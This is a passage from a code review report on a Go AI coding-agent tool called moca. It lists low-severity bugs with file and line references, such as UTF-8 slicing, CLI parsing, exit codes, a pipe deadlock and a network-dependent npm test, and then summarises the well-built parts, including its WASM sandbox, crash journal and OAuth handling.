- **L-17 (`internal/skills/instructions.go:29-31`, `session/journal.go:675-680`, `skills/seed.go:118-177`):** Mid-rune UTF-8 byte slicing in `LoadInstructions` and `session.clip`; `UpdateSeedSkills` checks symlinks only on the top-level skill dir, not nested subdirectories like `graphify/references/`.
- **L-18 (`internal/config/env.go:44-65`, `config.go:600-604, 788, 884`, `session/journal.go:490-530`, `writer.go:352-359`, `rebuild.go:72-83`, `update/update.go:136-153, 458-477`, `flock/lock_windows.go:34-105`):**
  - `EnvRefs` skips unmerged `c.Project.MCP.Servers`; `Validate` accepts empty `"env:"`; `applyDefaults` omits `UseProvider` for `c.Context.SummaryModel`.
  - `Journal.begin` doesn't re-stat `j.path` after `claim()` when `j.recs == nil`; `Writer.Close` leaves `w.f != nil`; `ApplyTrim` doesn't clamp negative `HeadBytes`/`TailBytes`.
  - `update.comparePre` uses `strconv.Atoi` (accepting `-1`/`+1`); `update.Install` skips `tmp.Sync()` before rename.
  - Windows `flock` `FILE_SHARE_DELETE` delete-pending window returns `ERROR_ACCESS_DENIED` instead of retrying/`ErrHeld`.
- **L-19 (`cmd/moca/cli.go:142-161, 180`, `oneshot.go:165-186`):** `moca -p - execute <plan.md>` fails to read stdin because the second `fs.Parse(a[2:])` resets `fs.actual`; `moca execute <plan.md> -p "/remember ..."` drops plan execution and runs `Agent.Remember`.
- **L-20 (`internal/mcp/stdio.go:204-213`, `manager.go:136-170, 430-445`, `cmd/moca/mcp.go`, `skills.go`, `update.go`, `acp/server.go:78-105`, `SPECS.md:329, 371`):**
  - `stdioTransport.readLoop` writes server→client replies synchronously on the stdout reader goroutine (potential pipe deadlock).
  - Pre-cancelled `ctx` in `Manager.ensure`/`IndexAll` still spawns & kills stdio subprocesses; `runMCPIndex` and `runUpdate` return exit `1` instead of `130` on cancel.
  - `runMCPImport` writes errors to stdout, ignores extra args, and `confirm` panics on `stdin == nil`; `moca skills list` ignores extra args and `skills fork` maps I/O errors to exit `2`.
  - ACP `Server.Request` only passes `ctx` to `prompt` (ignoring `$/cancel_request` on `session/new`/`load`/`resume`/`authenticate`); minor SPECS §9.5 drift on `/remember` advertisement, unused `codeAuthRequired = -32000`, and `default` vs `ask` mode help text.
- **L-21 (`internal/tools/shell_judge_test.go:31`):** `TestShellJudgeStep/allow` executes a live `npm install left-pad` against the public npm registry in `t.TempDir()` whenever `npm` is on `PATH`, timing out after 30s in offline/sandboxed environments and making unit tests network-dependent. **Fix:** Run a deterministic local command (e.g. `true` or `echo ok`) with `fakeCmds{unsure: []string{"npm"}}` (matching `TestShellUnsureNotLearnableNoAlways` at line 74).

---

## What Looks Solid

- **Strict architecture & leaf hygiene:** Import direction holds cleanly across all 17 core packages; `llm`, `secret`, `flock`, `update`, `compact`, and `codemode` are clean leaves; `acp` and `tui` never cross-import; zero stray stdout/stderr writes in `internal/acp` or `internal/mcp`.
- **Wazero/QuickJS codemode sandbox (`internal/codemode/`):** Raw WASM import-section validation (`imports.go`), pinned memory limits, blocked WASI filesystem/network imports, `VerifyPrelude` global deletion and intrinsic capture, host-side `faultClass`, `activeClock` budget pause/resume, and `WithCloseOnContextDone(true)` termination are well-engineered.
- **Crash-journal durability & pairing (`internal/session/journal.go`, `rebuild.go`, `delete.go`):** Two-descriptor ownership probe, fsync-before-retire ordering, torn-tail vs corrupt-record distinction, occurrence-aware FIFO `RepairPairs`, and lock-checked tombstone deletion are strong foundations.
- **OAuth & streaming transport fundamentals (`internal/provider/`):** PKCE S256 with checked entropy, RS256-only ID-token verification (blocking `alg: none`/`HS256` confusion), `127.0.0.1` loopback binding, `flock`-locked `0600` rotating refresh store, and clean child-context SSE teardown without goroutine leaks.
- **Rule-engine DP & GNU getopt modeling (`internal/permissions/rules.go`, `auto_getopt.go`, `auto_git.go`, `rtk.go`):** Polynomial memoised wildcard matching (ReDoS-free), faithful GNU `getopt_long` parsing, conservative `git` / interpreter classification, and thorough Unix `rtk` unwrapping.
- **Compaction core (`internal/compact/`):** Clean, provider-agnostic, UTF-8-safe budgeting, cut-point selection preserving tool-use/result pairing, and structured file-tracking summaries.
